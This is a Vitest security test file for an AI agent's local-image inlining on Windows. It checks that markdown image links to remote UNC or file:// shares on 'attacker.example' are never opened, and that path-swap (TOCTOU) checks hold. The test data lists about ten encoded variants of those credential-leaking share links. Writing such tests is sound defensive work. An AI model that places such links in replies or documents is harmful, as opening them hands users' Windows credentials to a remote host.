import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"

// The bridge on Windows: paths follow win32 rules, and every file the bridge
// would open is recorded instead of opened.
const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
const PNG_DATA = `data:image/png;base64,${PNG.toString("base64")}`
const BASE_DEV = 1n
// A 64-bit NTFS file ID beyond Number.MAX_SAFE_INTEGER so a non-bigint stat
// check would lose precision and miss adjacent IDs.
const BASE_INO = (1n << 60n) + 1n
const opened: string[] = []
let openFds = 0
let reads = 0
let lstatIdentity = { dev: BASE_DEV, ino: BASE_INO }
let fstatIdentity = { dev: BASE_DEV, ino: BASE_INO }
let realpathOverride: ((p: string) => string) | null = null
let lstatBigintCalls: boolean[] = []
let fstatBigintCalls: boolean[] = []

vi.mock("node:path", async () => {
  const path = await vi.importActual<typeof import("node:path")>("node:path")
  return { ...path.win32, default: path.win32 }
})

vi.mock("node:os", async () => {
  const os = await vi.importActual<typeof import("node:os")>("node:os")
  return { ...os, tmpdir: () => "C:\\Temp" }
})

vi.mock("node:fs", async () => {
  const fs = await vi.importActual<typeof import("node:fs")>("node:fs")
  const path = await vi.importActual<typeof import("node:path")>("node:path")
  return {
    ...fs,
    realpathSync: (p: string) => {
      if (/^[\\/]{2}/.test(p)) opened.push(p)
      if (realpathOverride) return realpathOverride(p)
      return path.win32.resolve(p)
    },
    lstatSync: (p: string, options?: { bigint?: boolean }) => {
      opened.push(p)
      const useBigint = options?.bigint === true
      lstatBigintCalls.push(useBigint)
      return {
        dev: useBigint ? lstatIdentity.dev : Number(lstatIdentity.dev),
        ino: useBigint ? lstatIdentity.ino : Number(lstatIdentity.ino),
        isSymbolicLink: () => false,
        isFile: () => true,
      }
    },
    openSync: (p: string) => {
      opened.push(p)
      openFds += 1
      return 42
    },
    fstatSync: (_fd: number, options?: { bigint?: boolean }) => {
      const useBigint = options?.bigint === true
      fstatBigintCalls.push(useBigint)
      return {
        dev: useBigint ? fstatIdentity.dev : Number(fstatIdentity.dev),
        ino: useBigint ? fstatIdentity.ino : Number(fstatIdentity.ino),
        size: useBigint ? BigInt(PNG.length) : PNG.length,
        isFile: () => true,
      }
    },
    readSync: (
      _fd: number,
      buffer: Buffer,
      offset: number,
      length: number,
      position: number | null,
    ) => {
      reads += 1
      const start = position ?? 0
      if (start >= PNG.length) return 0
      const end = Math.min(PNG.length, start + length)
      PNG.copy(buffer, offset, start, end)
      return end - start
    },
    closeSync: () => {
      openFds -= 1
    },
  }
})

const originalPlatform = Object.getOwnPropertyDescriptor(process, "platform")

describe("inlineLocalImages on Windows", () => {
  beforeEach(() => {
    Object.defineProperty(process, "platform", {
      value: "win32",
      configurable: true,
    })
    opened.length = 0
    openFds = 0
    reads = 0
    lstatIdentity = { dev: BASE_DEV, ino: BASE_INO }
    fstatIdentity = { dev: BASE_DEV, ino: BASE_INO }
    realpathOverride = null
    lstatBigintCalls = []
    fstatBigintCalls = []
  })

  afterEach(() => {
    if (originalPlatform) {
      Object.defineProperty(process, "platform", originalPlatform)
    }
  })

  it("never opens a path on another machine, which would hand it the user's credentials", async () => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")
    const references = [
      "![a](\\\\attacker.example\\share\\a.png)",
      "![b](//attacker.example/share/b.png)",
      "![c](file://attacker.example/share/c.png)",
      "![d](%5C%5Cattacker.example%5Cshare%5Cd.png)",
      "![j](%5C%5Cattacker.example%5Cshare%5C50%.png)",
      "![e](\\\\attacker.example\\share\\50%.png)",
      "![f](//attacker.example/share/50%.png)",
      "![g](file://attacker.example/share/50%.png)",
      "![h](file:////attacker.example/share/50%.png)",
      "![i](file:///%5C%5Cattacker.example/share/50%.png)",
    ].join(" ")

    // When a reply repeats them
    const text = inlineLocalImages(references, "C:\\work")

    // Then none is opened, and they stay as written
    expect(opened).toEqual([])
    expect(text).toBe(references)
  })

  it("reads rooted drive images inside cwd or tmpdir and refuses drive-relative, POSIX /tmp, or outside paths", async () => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")

    // When
    const text = inlineLocalImages(
      "![a](C:\\work\\a.png) ![b](C:/work/b.png) ![t](C:\\Temp\\t.png) ![c](C:relative.png) ![posix](/tmp/posix.png) ![out](D:\\outside\\secret.png)",
      "C:\\work",
    )

    // Then paths inside cwd or tmpdir are inlined; drive-relative, /tmp, and outside paths are never opened
    expect(opened.filter((p) => p.endsWith(".png"))).toEqual([
      "C:\\work\\a.png",
      "C:\\work\\a.png",
      "C:\\work\\b.png",
      "C:\\work\\b.png",
      "C:\\Temp\\t.png",
      "C:\\Temp\\t.png",
    ])
    expect(openFds).toBe(0)
    expect(text).toBe(
      `![a](${PNG_DATA}) ![b](${PNG_DATA}) ![t](${PNG_DATA}) ![c](C:relative.png) ![posix](/tmp/posix.png) ![out](D:\\outside\\secret.png)`,
    )
  })

  it.each([
    ["out/chart.png", "C:\\work\\out\\chart.png"],
    ["out/50%.png", "C:\\work\\out\\50%.png"],
    ["C:\\work\\50%.png", "C:\\work\\50%.png"],
  ])("still reads an image in the agent's folder: %s", async (ref, path) => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")

    // When
    const text = inlineLocalImages(`![chart](${ref})`, "C:\\work")

    // Then
    expect(opened).toContain(path)
    expect(openFds).toBe(0)
    expect(text).toBe(`![chart](${PNG_DATA})`)
  })

  it.each([
    ["64-bit inode", { dev: BASE_DEV, ino: BASE_INO + 1n }],
    ["device", { dev: BASE_DEV + 1n, ino: BASE_INO }],
  ])(
    "refuses to inline when fstat %s differs from lstat after opening",
    async (_label, swapped) => {
      // Given an opened descriptor whose bigint (dev, ino) differs from lstat
      const { inlineLocalImages } = await import("../agent/localImages.js")
      fstatIdentity = swapped

      // When attempting to inline the image
      const text = inlineLocalImages("![chart](out/chart.png)", "C:\\work")

      // Then bigint stats were requested, no bytes were read, the fd is closed, and the link stays literal
      expect(lstatBigintCalls).toEqual([true])
      expect(fstatBigintCalls).toEqual([true])
      expect(reads).toBe(0)
      expect(openFds).toBe(0)
      expect(text).toBe("![chart](out/chart.png)")
    },
  )

  it("refuses to inline when realpathSync changes after opening", async () => {
    // Given a path whose canonical resolution changes when re-checked after open
    const { inlineLocalImages } = await import("../agent/localImages.js")
    realpathOverride = (p) =>
      p.endsWith(".png") ? "D:\\outside\\chart.png" : p

    // When attempting to inline the image
    const text = inlineLocalImages("![chart](out/chart.png)", "C:\\work")

    // Then no bytes were read, the fd is closed, and the image is not inlined
    expect(reads).toBe(0)
    expect(openFds).toBe(0)
    expect(text).toBe("![chart](out/chart.png)")
  })
})
